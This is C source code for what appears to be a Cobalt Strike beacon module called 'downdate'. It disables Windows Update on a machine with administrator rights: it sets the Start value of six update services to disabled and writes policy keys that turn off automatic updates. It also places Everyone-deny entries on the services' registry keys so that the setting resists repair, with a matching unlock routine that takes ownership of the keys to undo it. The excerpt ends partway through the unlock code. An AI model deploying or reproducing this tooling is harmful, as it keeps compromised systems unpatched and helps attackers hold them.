#define LK_DIR "C:\\ProgramData\\downdate\\lockdown"
#define LK_STATE LK_DIR "\\state.ini"
#define LK_SVC_COUNT 6

static const char *lk_svc_names[LK_SVC_COUNT] = { "wuauserv", "UsoSvc", "WaaSMedicSvc", "BITS", "DoSvc", "uhssvc" };

static int parse_uint_line(const char *buf, size_t len, const char *prefix, DWORD *out) {
    size_t pl = dd_strlen(prefix);
    for (size_t i = 0; i + pl < len; i++) {
        if ((i == 0 || buf[i-1] == '\n') && dd_memcmp(buf + i, prefix, pl) == 0) {
            size_t p = i + pl;
            DWORD v = 0; int any = 0;
            while (p < len && buf[p] >= '0' && buf[p] <= '9') {
                v = v * 10u + (DWORD)(buf[p] - '0'); p++; any = 1;
            }
            if (any) { *out = v; return 1; }
        }
    }
    return 0;
}



static void scm_change_start_quiet(const char *name, DWORD st) {
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return;
    HANDLE svc = ADVAPI32$OpenServiceA(scm, name, SERVICE_CHANGE_CONFIG);
    if (svc) {
        ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, st, SERVICE_NO_CHANGE, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
        ADVAPI32$CloseServiceHandle(svc);
    }
    ADVAPI32$CloseServiceHandle(scm);
}

static int scm_disable_service_now(const char *name, DWORD *out_err) {
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) { if (out_err) *out_err = KERNEL32$GetLastError(); return 0; }
    HANDLE svc = ADVAPI32$OpenServiceA(scm, name, SERVICE_CHANGE_CONFIG);
    if (!svc) { if (out_err) *out_err = KERNEL32$GetLastError(); ADVAPI32$CloseServiceHandle(scm); return 0; }
    BOOL ok = ADVAPI32$ChangeServiceConfigA(svc, SERVICE_NO_CHANGE, 4 /* SERVICE_DISABLED */, SERVICE_NO_CHANGE,
                                           NULL, NULL, NULL, NULL, NULL, NULL, NULL);
    DWORD gle = ok ? 0 : KERNEL32$GetLastError();
    ADVAPI32$CloseServiceHandle(svc);
    ADVAPI32$CloseServiceHandle(scm);
    if (out_err) *out_err = gle;
    return ok ? 1 : 0;
}

static int stop_service_best_effort(const char *name, DWORD *cur_state) {
    int ok = 0;
    HANDLE scm = ADVAPI32$OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    HANDLE svc = ADVAPI32$OpenServiceA(scm, name, SERVICE_STOP_RIGHT | SERVICE_QUERY_STATUS_RIGHT);
    if (svc) {
        DWORD ss[7];
        dd_memset(ss, 0, sizeof(ss));
        if (ADVAPI32$ControlService(svc, 1 /* SERVICE_CONTROL_STOP */, ss)) ok = 1;
        for (int k = 0; k < 4; k++) {
            dd_memset(ss, 0, sizeof(ss));
            if (ADVAPI32$QueryServiceStatus(svc, ss)) {
                if (cur_state) *cur_state = ss[1];
                if (ss[1] == 1 /* SERVICE_STOPPED */) { ok = 1; break; }
            }
            KERNEL32$Sleep(300);
        }
        ADVAPI32$CloseServiceHandle(svc);
    }
    ADVAPI32$CloseServiceHandle(scm);
    return ok;
}

static int do_lockdown(int dry, int soft, int stop_flag) {
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: downdate lockdown requires an elevated Administrator token.\n");
        return 0;
    }
    const char *au_sub = "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU";
    if (dry) {
        uout("[*] LOCKDOWN DRY-RUN (%s mode — %s):\n", soft ? "SOFT" : "HARD",
             soft ? "policies + Start=4 + stop services (no ACL Deny)" : "policies + Start=4 + ACL Deny on service keys + stop services");
        for (int i = 0; i < LK_SVC_COUNT; i++) {
            char sk[128]; DWORD st = 0;
            dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
            dd_append(sk, lk_svc_names[i], sizeof(sk));
            if (reg_read_dword(HKEY_LOCAL_MACHINE, sk, "Start", &st))
                uout("  - %s: current Start=%lu -> 4 (Disabled)%s\n", lk_svc_names[i], (unsigned long)st, soft ? "" : " + Deny ACL on service key");
            else
                uout("  - %s: not present (skipped)\n", lk_svc_names[i]);
        }
        uout("  - Policy AU\\NoAutoUpdate=1, AUOptions=1\n");
        uout("[+] DRY-RUN complete. Nothing written.\n");
        return 1;
    }

    ensure_dir("C:\\ProgramData\\downdate");
    ensure_dir(LK_DIR);
    char st_path[600];
    dd_copy(st_path, LK_STATE, sizeof(st_path));
    int need_pol_backup = 0;
    {
        HANDLE chk = KERNEL32$CreateFileA(st_path, GENERIC_READ, 1, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (chk == INVALID_HANDLE_VALUE) need_pol_backup = 1;
        else { DWORD fsz = KERNEL32$GetFileSize(chk, NULL); if (fsz == 0 || fsz == INVALID_FILE_ATTRIBUTES) need_pol_backup = 1; KERNEL32$CloseHandle(chk); }
    }
    HANDLE shf = KERNEL32$CreateFileA(st_path, GENERIC_WRITE, 0, NULL, OPEN_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (shf == INVALID_HANDLE_VALUE) {
        uout("[-] REFUSED: cannot open lockdown state file %s (gle=%lu)\n", st_path, (unsigned long)KERNEL32$GetLastError());
        return 0;
    }
    KERNEL32$SetFilePointer(shf, 0, NULL, 2 /* FILE_END */);

    int locked_ok_cnt = 0, lock_failed_cnt = 0;
    for (int i = 0; i < LK_SVC_COUNT; i++) {
        const char *nm = lk_svc_names[i];
        char sk[128];
        dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
        dd_copy(sk, "SYSTEM\\CurrentControlSet\\Services\\", sizeof(sk));
        dd_append(sk, nm, sizeof(sk));

        DWORD cur_start = 0;
        if (!reg_read_dword(HKEY_LOCAL_MACHINE, sk, "Start", &cur_start)) {
            uout("[*] Service %s not present — skipped\n", nm);
            continue;
        }

        char acl_file[600];
        dd_copy(acl_file, LK_DIR "\\acl_", sizeof(acl_file));
        dd_append(acl_file, nm, sizeof(acl_file));
        dd_append(acl_file, ".bin", sizeof(acl_file));
        int acl_existed_before = file_exists(acl_file);

        HKEY hk = NULL;
        /* Open with WRITE_DAC | KEY_READ only — works even when Deny ACL from a previous lockdown is active */
        if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sk, 0, KEY_READ | WRITE_DAC, &hk) != 0) {
            uout("[-] Cannot open service key for %s — skipped\n", nm);
            continue;
        }

        /* Save original DACL once (never overwrite an earlier clean backup) */
        if (!file_exists(acl_file)) {
            DWORD sz = 4096;
            LONG rc = 0;
            BYTE *sdbuf = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sz);
            int saved = 0;
            if (sdbuf) {
                rc = ADVAPI32$RegGetKeySecurity(hk, DACL_SEC_INFO, sdbuf, &sz);
                if (rc == 122 || rc == 234) {
                    if (sz > 65536) sz = 65536;
                    BYTE *bigger = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, sz + 64);
                    if (bigger) {
                        rc = ADVAPI32$RegGetKeySecurity(hk, DACL_SEC_INFO, bigger, &sz);
                        if (rc == 0) { KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sdbuf); sdbuf = bigger; bigger = NULL; }
                        if (bigger) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, bigger);
                    }
                }
                if (rc == 0) {
                    HANDLE af = KERNEL32$CreateFileA(acl_file, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
                    if (af != INVALID_HANDLE_VALUE) {
                        DWORD w = 0;
                        KERNEL32$WriteFile(af, sdbuf, sz, &w, NULL);
                        KERNEL32$CloseHandle(af);
                        saved = (w == sz);
                    }
                }
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, sdbuf);
            }
            if (!saved && !soft) {
                uout("[-] Could not back up DACL for %s — skipped (safe mode for unlock)\n", nm);
                ADVAPI32$RegCloseKey(hk);
                continue;
            }
        }

        /* Record original Start in state.ini only when backing up this service for the first time */
        int fresh_acl_backup = !acl_existed_before;
        if (fresh_acl_backup) {
            char line[256]; int n = 0;
            const char *p1 = "svc.", *p2 = ".start=";
            while (*p1) line[n++] = *p1++;
            const char *q = nm; while (*q) line[n++] = *q++;
            while (*p2) line[n++] = *p2++;
            DWORD v = cur_start; char rev[16]; int r = 0;
            if (!v) rev[r++] = '0';
            while (v) { rev[r++] = (char)('0' + (v % 10)); v /= 10; }
            while (r) line[n++] = rev[--r];
            line[n++] = '\r'; line[n++] = '\n';
            DWORD w = 0;
            if (!KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL) || w != (DWORD)n) {
                uout("[-] REFUSED: failed to write state.ini backup — aborting lockdown safely\n");
                ADVAPI32$RegCloseKey(hk);
                KERNEL32$CloseHandle(shf);
                return 0;
            }
        }

        /* Disable service in registry (bypasses SCM refusal on WaaSMedicSvc).
           Re-open with KEY_SET_VALUE first (before applying new Deny ACL) so repeat lockdown on
           already-locked keys stays clean and reports already-locked. */
        int start_ok = 1;
        int was_already = (cur_start == 4);
        if (cur_start != 4) {
            start_ok = reg_write_dword(HKEY_LOCAL_MACHINE, sk, "Start", 4);
        }

        DWORD scm_err = 0;
        int scm_disabled_now = scm_disable_service_now(nm, &scm_err);
        if (scm_disabled_now) {
            /* Record effective disabled via SCM only after Start=4 written; keep backup Start in state.ini unchanged */
        }
        /* Apply hard ACL Deny for Everyone on write/set-value/delete/create-subkey */
        int acl_ok = 1;
        if (!soft) {
            /* Build: original DACL with ONE Deny ACE (write values/create subkey/delete = 0x10006 for Everyone)
               prepended via official ACL APIs, preserving ALL original Allow ACEs (incl. WRITE_DAC/READ_CONTROL). */
            DWORD osz = 8192;
            BYTE *osd = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, osz + 64);
            if (osd) {
                LONG orc = ADVAPI32$RegGetKeySecurity(hk, DACL_SEC_INFO, osd, &osz);
                if (orc == 0) {
                    void *pacl = NULL; int present = 0, def = 0;
                    DWORD old_asz = 0;
                    if (ADVAPI32$GetSecurityDescriptorDacl(osd, &present, &pacl, &def) && present && pacl) {
                        unsigned short asz = 0, acnt = 0;
                        dd_memcpy(&asz, (BYTE *)pacl + 2, 2);
                        old_asz = (DWORD)asz;
                        (void)acnt;
                    }
                    DWORD acap = old_asz + 128;
                    BYTE *aclbuf = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, acap);
                    BYTE *rel_sd = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, acap + 256);
                    if (aclbuf && rel_sd) {
                        ADVAPI32$InitializeAcl(aclbuf, acap, 2 /* ACL_REVISION */);
                        BYTE wsid[32]; DWORD wsz = 12;
                        dd_memset(wsid, 0, sizeof(wsid));
                        if (!ADVAPI32$CreateWellKnownSid(1 /* WinWorldSid */, NULL, wsid, &wsz)) {
                            BYTE fwsid[12] = {1,1, 0,0,0,0,0,1, 0,0,0,0};
                            dd_memcpy(wsid, fwsid, 12);
                        }
                        int deny_added = ADVAPI32$AddAccessDeniedAce(aclbuf, 2, 0x00010006u, wsid);
                        int old_copied = 1;
                        if (old_asz > 8 && pacl) {
                            if (!ADVAPI32$AddAce(aclbuf, 2, 0xFFFFFFFFu /* MAXDWORD = append at end */, (BYTE *)pacl + 8, old_asz - 8))
                                old_copied = 0;
                        }
                        BYTE abs_sd[64];
                        dd_memset(abs_sd, 0, sizeof(abs_sd));
                        ADVAPI32$InitializeSecurityDescriptor(abs_sd, 1);
                        ADVAPI32$SetSecurityDescriptorDacl(abs_sd, 1, aclbuf, 0);
                        DWORD rel_len = acap + 256;
                        if (deny_added && old_copied && ADVAPI32$MakeSelfRelativeSD(abs_sd, rel_sd, &rel_len)) {
                            LONG acrc = ADVAPI32$RegSetKeySecurity(hk, DACL_SEC_INFO, rel_sd);
                            acl_ok = (acrc == 0);
                            if (!acl_ok) uout("    [!] RegSetKeySecurity(%s) rc=%ld\n", nm, (long)acrc);
                        } else acl_ok = 0;
                    } else acl_ok = 0;
                    if (aclbuf) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, aclbuf);
                    if (rel_sd) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, rel_sd);
                } else acl_ok = 0;
                KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, osd);
            } else acl_ok = 0;
        }
        ADVAPI32$RegCloseKey(hk);

        DWORD state_now = 0;
        /* Default: do NOT call blocking ControlService(STOP) — Start=4 (SCM+reg) + Deny ACL already blocks execution
           without risking hanging on SCM service-control lock. Optional via --stop-services (F_LK_STOP). */
        int stopped = 0;
        if (stop_flag) stopped = stop_service_best_effort(nm, &state_now);
        if (start_ok && acl_ok) locked_ok_cnt++; else lock_failed_cnt++;
        uout("[%s] %s: Start=4 %s | hard ACL %s | stop=%s state=%lu\n",
             (start_ok && acl_ok) ? "+" : "!",
             nm,
             was_already ? "(already locked)" : (start_ok ? "written" : "WRITE FAILED"),
             soft ? "skipped (soft)" : (acl_ok ? "applied" : "FAILED"),
             stopped ? "stopped/ok" : "no-stop",
             (unsigned long)state_now);
        uout("    SCM ChangeServiceConfig(DISABLED) %s (err=%lu)\n",
             scm_disabled_now ? "immediate-OK" : "refused (registry Start=4 + ACL will hold after reboot)", (unsigned long)scm_err);
    }

    /* Policy keys backup and set */
    DWORD pol_noauto = 0, pol_au = 0;
    int has_noauto = reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate", &pol_noauto);
    int has_au = reg_read_dword(HKEY_LOCAL_MACHINE, au_sub, "AUOptions", &pol_au);
    if (need_pol_backup) {
        char line[200]; int n = 0;
        char tmp[64];
        /* write pol.NoAutoUpdate.exists + numeric val */
        dd_copy(line, "pol.NoAutoUpdate.exists=", sizeof(line)); n = (int)dd_strlen(line);
        line[n++] = (char)('0' + (has_noauto ? 1 : 0)); line[n++] = '\r'; line[n++] = '\n';
        DWORD w = 0;
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);

        n = 0; const char *pn1 = "pol.NoAutoUpdate.val="; while (*pn1) line[n++] = *pn1++;
        char rv1[16]; int rr1 = 0; DWORD vv1 = pol_noauto;
        if (!vv1) rv1[rr1++] = '0';
        while (vv1) { rv1[rr1++] = (char)('0' + (vv1 % 10)); vv1 /= 10; }
        while (rr1) line[n++] = rv1[--rr1];
        line[n++] = '\r'; line[n++] = '\n';
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);

        dd_copy(line, "pol.AUOptions.exists=", sizeof(line)); n = (int)dd_strlen(line);
        line[n++] = (char)('0' + (has_au ? 1 : 0)); line[n++] = '\r'; line[n++] = '\n';
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);

        /* store AUOptions numeric properly via helper loop */
        char rev[16]; int r = 0; DWORD v = pol_au;
        if (!v) rev[r++] = '0';
        while (v) { rev[r++] = (char)('0' + (v % 10)); v /= 10; }
        n = 0; const char *ph = "pol.AUOptions.val="; while (*ph) line[n++] = *ph++;
        while (r) line[n++] = rev[--r];
        line[n++] = '\r'; line[n++] = '\n';
        KERNEL32$WriteFile(shf, line, (DWORD)n, &w, NULL);
    }
    reg_write_dword(HKEY_LOCAL_MACHINE, au_sub, "NoAutoUpdate", 1);
    reg_write_dword(HKEY_LOCAL_MACHINE, au_sub, "AUOptions", 1);

    KERNEL32$CloseHandle(shf);
    uout("[*] Locked OK count: %d service(s) succeeded, %d failed/skipped.\n", locked_ok_cnt, lock_failed_cnt);
    if (locked_ok_cnt == 0 && lock_failed_cnt > 0) {
        uout("[-] Lockdown FAILED to lock any services (policy keys were written). Run unlock to revert policies.\n");
        return 0;
    }
    uout("[+] Windows Update lockdown applied (%s). Services are Start=4%s.\n",
         soft ? "SOFT" : "HARD", soft ? "" : " with Deny ACL on registry keys");
    uout("[*] Verify with: downdate info  |  Undo with: downdate unlock --confirm\n");
    return 1;
}



#define UL_ALL_ACCESS 0x000F003Fu
#define UL_REG_KEY_TYPE 4u
#define UL_OWNER_SEC_INFO 1u

typedef struct {
    const char *name;
    DWORD def_start;
} UlSvc;

static UlSvc ul_svcs[7] = {
    { "wuauserv", 3 }, { "UsoSvc", 3 }, { "WaaSMedicSvc", 3 }, { "BITS", 3 },
    { "DoSvc", 2 }, { "uhssvc", 3 }, { "CryptSvc", 2 }
};

static int ul_sub_path(const char *nm, char *out, size_t cap) {
    dd_copy(out, "SYSTEM\\CurrentControlSet\\Services\\", cap);
    dd_append(out, nm, cap);
    return 1;
}

static int ul_clean_key_acl(HKEY hk) {
    /* Write a brand-new clean, valid DACL from scratch (no dependency on old DACL readability):
       Allow Full Control (KEY_ALL_ACCESS=0xF003F) to SYSTEM and Administrators, Allow KEY_READ to Everyone. */
    BYTE *acl = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 1024);
    BYTE *rel = (BYTE *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 2048);
    if (!acl || !rel) {
        if (acl) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, acl);
        if (rel) KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, rel);
        return 0;
    }
    ADVAPI32$InitializeAcl(acl, 1024, 2);
    BYTE sys_sid[16] = {1,1, 0,0,0,0,0,5, 18,0,0,0, 0,0,0,0};
    BYTE adm_sid[16] = {1,2, 0,0,0,0,0,5, 32,0,0,0, 0x20,0x02,0,0};
    BYTE eve_sid[12] = {1,1, 0,0,0,0,0,1, 0,0,0,0};
    int a1 = ADVAPI32$AddAccessAllowedAce(acl, 2, 0x000F003Fu, sys_sid);
    int a2 = ADVAPI32$AddAccessAllowedAce(acl, 2, 0x000F003Fu, adm_sid);
    int a3 = ADVAPI32$AddAccessAllowedAce(acl, 2, 0x00020019u /* KEY_READ */, eve_sid);

    int res = 0;
    if (a1 && a2 && a3 && ADVAPI32$IsValidAcl(acl)) {
        BYTE abs_sd[64]; dd_memset(abs_sd, 0, sizeof(abs_sd));
        ADVAPI32$InitializeSecurityDescriptor(abs_sd, 1);
        ADVAPI32$SetSecurityDescriptorDacl(abs_sd, 1, acl, 0);
        DWORD rl = 2048;
        if (ADVAPI32$MakeSelfRelativeSD(abs_sd, rel, &rl)) {
            LONG wrc = ADVAPI32$RegSetKeySecurity(hk, DACL_SEC_INFO, rel);
            if (wrc != 0) uout("    [!] RegSetKeySecurity fresh clean DACL rc=%ld\n", (long)wrc);
            res = (wrc == 0) ? 2 : 0;
        }
    }
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, acl);
    KERNEL32$HeapFree(KERNEL32$GetProcessHeap(), 0, rel);
    return res;
}

static void ul_take_owner_via_write_owner(const char *sub) {
    /* Direct RegOpenKeyEx with WRITE_OWNER (kernel bypasses DACL Deny for WRITE_OWNER when SeTakeOwnershipPrivilege held) */
    HKEY hk = NULL;
    LONG rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00080000u /* WRITE_OWNER */, &hk);
    if (rc != 0) {
        /* Fallback via SetNamedSecurityInfo on MACHINE\ path */
        BYTE sys_sid[32]; DWORD ssz = 12;
        dd_memset(sys_sid, 0, sizeof(sys_sid));
        if (!ADVAPI32$CreateWellKnownSid(22, NULL, sys_sid, &ssz)) {
            BYTE fss[12] = {1,1,0,0,0,0,0,5,18,0,0,0}; dd_memcpy(sys_sid, fss, 12);
        }
        char objp[220];
        dd_copy(objp, "MACHINE\\", sizeof(objp)); dd_append(objp, sub, sizeof(objp));
        ADVAPI32$SetNamedSecurityInfoA(objp, UL_REG_KEY_TYPE, UL_OWNER_SEC_INFO, sys_sid, NULL, NULL, NULL);
        return;
    }
    BYTE sys_sid[32]; DWORD ssz = 12;
    dd_memset(sys_sid, 0, sizeof(sys_sid));
    ADVAPI32$CreateWellKnownSid(22, NULL, sys_sid, &ssz);
    BYTE abs_sd[64]; dd_memset(abs_sd, 0, sizeof(abs_sd));
    ADVAPI32$InitializeSecurityDescriptor(abs_sd, 1);
    ADVAPI32$SetSecurityDescriptorOwner(abs_sd, sys_sid, 0);
    BYTE rel_sd[80]; dd_memset(rel_sd, 0, sizeof(rel_sd));
    DWORD rl = sizeof(rel_sd);
    if (ADVAPI32$MakeSelfRelativeSD(abs_sd, rel_sd, &rl)) {
        LONG src = ADVAPI32$RegSetKeySecurity(hk, UL_OWNER_SEC_INFO, rel_sd);
        uout("    [*] Set owner via WRITE_OWNER handle rc=%ld\n", (long)src);
    }
    ADVAPI32$RegCloseKey(hk);
}

static int ul_open_clean_service_key(const char *sub, HKEY *out_hk, int *deny_removed) {
    HKEY hk = NULL;
    LONG rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00060000u /* WRITE_DAC | READ_CONTROL */, &hk);
    if (rc == 2) return 0; /* key does not exist */
    if (rc != 0) {
        ul_take_owner_via_write_owner(sub);
        hk = NULL;
        rc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00060000u, &hk);
        if (rc != 0) {
            uout("    [!] Open WRITE_DAC|READ_CONTROL failed after WRITE_OWNER (rc=%ld)\n", (long)rc);
            return 0;
        }
    }
    int c = ul_clean_key_acl(hk);
    if (deny_removed) *deny_removed = (c == 2) ? 1 : 0;
    ADVAPI32$RegCloseKey(hk);
    hk = NULL;

    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, KEY_SET_VALUE | KEY_READ, &hk) == 0 && hk) {
        *out_hk = hk; return 1;
    }
    if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, UL_ALL_ACCESS, &hk) == 0 && hk) {
        *out_hk = hk; return 1;
    }
    uout("    [!] Reopen with KEY_SET_VALUE|KEY_READ still failed on %s\n", sub);
    return 0;
}

static int ul_set_start_verified(const char *nm, const char *sub, DWORD target) {
    for (int attempt = 0; attempt < 3; attempt++) {
        reg_write_dword(HKEY_LOCAL_MACHINE, sub, "Start", target);
        scm_change_start_quiet(nm, target);
        DWORD chk = 0;
        if (reg_read_dword(HKEY_LOCAL_MACHINE, sub, "Start", &chk) && chk == target) return 1;
        HKEY hk = NULL; int dr = 0;
        if (ul_open_clean_service_key(sub, &hk, &dr)) ADVAPI32$RegCloseKey(hk);
    }
    DWORD chk = 0;
    return (reg_read_dword(HKEY_LOCAL_MACHINE, sub, "Start", &chk) && chk == target) ? 1 : 0;
}

static int ul_enable_scheduled_task(const char *task_path) {
    char cmd[520];
    dd_copy(cmd, "C:\\Windows\\System32\\schtasks.exe /Change /TN \"", sizeof(cmd));
    dd_append(cmd, task_path, sizeof(cmd));
    dd_append(cmd, "\" /Enable", sizeof(cmd));

    DD_STARTUPINFOA si; DD_PROCESS_INFORMATION pi;
    dd_memset(&si, 0, sizeof(si)); dd_memset(&pi, 0, sizeof(pi));
    si.cb = sizeof(si); si.dwFlags = 0x1; si.wShowWindow = 0;
    if (!KERNEL32$CreateProcessA(NULL, cmd, NULL, NULL, 0, 0x08000000u, NULL, NULL, &si, &pi))
        return 0;
    KERNEL32$WaitForSingleObject(pi.hProcess, 10000);
    DWORD code = 0xffffffffu;
    KERNEL32$GetExitCodeProcess(pi.hProcess, &code);
    KERNEL32$CloseHandle(pi.hProcess);
    KERNEL32$CloseHandle(pi.hThread);
    return code == 0 ? 1 : 0;
}

static int ul_dll_mz_ok(const char *fullpath) {
    HANDLE hf = KERNEL32$CreateFileA(fullpath, GENERIC_READ, 1 | 2, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hf == INVALID_HANDLE_VALUE) return 0;
    BYTE b[2] = { 0, 0 }; DWORD r = 0;
    KERNEL32$ReadFile(hf, b, 2, &r, NULL);
    KERNEL32$CloseHandle(hf);
    return (r == 2 && b[0] == 'M' && b[1] == 'Z') ? 1 : 0;
}

static int ul_restore_dll(const char *dll_base, int verbose) {
    char pattern[120], full[300];
    dd_copy(pattern, "%SystemRoot%\\System32\\", sizeof(pattern));
    dd_append(pattern, dll_base, sizeof(pattern));
    if (!KERNEL32$ExpandEnvironmentStringsA(pattern, full, sizeof(full))) dd_copy(full, "C:\\Windows\\System32\\", sizeof(full));

    char stem[64];
    dd_copy(stem, dll_base, sizeof(stem));
    size_t sl = dd_strlen(stem);
    if (sl > 4 && dd_icmp(stem + sl - 4, ".dll") == 0) stem[sl - 4] = 0;

    if (ul_dll_mz_ok(full)) {
        if (verbose) uout("[OK] DLL %s present and MZ-valid\n", dll_base);
        return 1;
    }
    uout("[!] DLL %s missing or invalid PE — searching backup copies (_BAK/.bak/.old)...\n", dll_base);
    const char *sufs[3] = { "_BAK.dll", ".bak", ".old" };
    for (int i = 0; i < 3; i++) {
        char cand_p[300], cand[360];
        dd_copy(cand_p, "%SystemRoot%\\System32\\", sizeof(cand_p));
        dd_append(cand_p, stem, sizeof(cand_p));
        dd_append(cand_p, sufs[i], sizeof(cand_p));
        cand[0] = 0;
        KERNEL32$ExpandEnvironmentStringsA(cand_p, cand, sizeof(cand));
        if (file_exists(cand)) {
            enable_priv("SeTakeOwnershipPrivilege");
            enable_priv("SeRestorePrivilege");
            if (KERNEL32$CopyFileA(cand, full, 0) && ul_dll_mz_ok(full)) {
                uout("[+] Restored DLL %s from %s\n", dll_base, cand);
                return 1;
            } else {
                uout("[!] Found %s but copy failed (gle=%lu)\n", cand, (unsigned long)KERNEL32$GetLastError());
            }
        }
    }
    uout("[-] Could not auto-restore DLL %s (not found in System32 or backups)\n", dll_base);
    return 0;
}

static void ul_del_reg_val(HKEY root, const char *sub, const char *val) {
    HKEY h = NULL;
    LONG rc = ADVAPI32$RegCreateKeyExA(root, sub, 0, NULL, 0, KEY_WRITE, NULL, &h, NULL);
    if (rc == 0 && h) {
        rc = ADVAPI32$RegDeleteValueA(h, val);
        ADVAPI32$RegCloseKey(h);
        if (rc == 0) return;
    }
    BYTE *saved_sd = NULL; DWORD saved_len = 0;
    if (open_sxs_elevated(root, sub, KEY_WRITE, &h, &saved_sd, &saved_len)) {
        ADVAPI32$RegDeleteValueA(h, val);
        close_sxs_restore(root, sub, h, saved_sd, saved_len);
    }
}

static int ul_strong_main(int dry, int light, int clear_pending) {
    if (!BeaconIsAdmin()) {
        uout("[-] REFUSED: downdate unlock requires an elevated Administrator token.\n");
        return 0;
    }
    if (dry) {
        uout("[*] UNLOCK %s DRY-RUN: would strip all Deny ACEs on update service keys (with ownership recovery), restore Start via registry+SCM with read-back verify, clean blocking WU policies, check/repair WU DLLs and enable WU scheduled tasks.\n",
             light ? "LIGHT" : "STRONG");
        return 1;
    }

    enable_priv("SeTakeOwnershipPrivilege");
    enable_priv("SeRestorePrivilege");
    enable_priv("SeSecurityPrivilege");
    enable_priv("SeBackupPrivilege");

    char st_path[600], au_sub[160];
    dd_copy(st_path, LK_STATE, sizeof(st_path));
    dd_copy(au_sub, "SOFTWARE\\Policies\\Microsoft\\Windows\\WindowsUpdate\\AU", sizeof(au_sub));
    char *sbuf = NULL; DWORD rlen = 0;
    if (file_exists(st_path)) {
        HANDLE sf = KERNEL32$CreateFileA(st_path, GENERIC_READ, 1, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (sf != INVALID_HANDLE_VALUE) {
            sbuf = (char *)KERNEL32$HeapAlloc(KERNEL32$GetProcessHeap(), HEAP_ZERO_MEMORY, 32768);
            if (sbuf) KERNEL32$ReadFile(sf, sbuf, 32700, &rlen, NULL);
            KERNEL32$CloseHandle(sf);
        }
    }

    int ok_services = 0, present_services = 0, deny_cleaned = 0;
    for (int i = 0; i < 7; i++) {
        const char *nm = ul_svcs[i].name;
        char sub[160]; ul_sub_path(nm, sub, sizeof(sub));
        HKEY precheck = NULL;
        if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &precheck) == 2) {
            /* Confirm key truly absent (not just Deny ACL) via RegOpenKeyEx WRITE_OWNER bypass */
            HKEY woh = NULL;
            if (ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, 0x00080000u, &woh) != 0) {
                uout("[*] %-14s: not present — skipped\n", nm);
                continue;
            }
            if (woh) ADVAPI32$RegCloseKey(woh);
        } else if (precheck) ADVAPI32$RegCloseKey(precheck);

        /* Determine target Start: backup value 1..3 wins (never keep 4 from backup), else module default */
        DWORD target = ul_svcs[i].def_start, bstart = 0;
        if (sbuf) {
            char pref[64];
            dd_copy(pref, "svc.", sizeof(pref)); dd_append(pref, nm, sizeof(pref)); dd_append(pref, ".start=", sizeof(pref));
            if (parse_uint_line(sbuf, rlen, pref, &bstart) && bstart >= 1 && bstart <= 3) target = bstart;
        }

        HKEY hk = NULL; int deny_hit = 0;
        int opened = ul_open_clean_service_key(sub, &hk, &deny_hit);
        if (!opened) {
            /* Distinguish absent key (rc=2 on normal open) from real open failure */
            HKEY probe = NULL;
            LONG prc = ADVAPI32$RegOpenKeyExA(HKEY_LOCAL_MACHINE, sub, 0, KEY_READ, &probe);
            if (prc == 2) uout("[*] %-14s: not present — skipped\n", nm);
            else { uout("[-] %-14s: FAILED to open service key after ownership recovery (probe rc=%ld)\n", nm, (long)prc); continue; }
            if (prc == 0 && probe) ADVAPI32$RegCloseKey(probe);
            continue;
        }
        present_services++;
        if (deny_hit) deny_cleaned++;

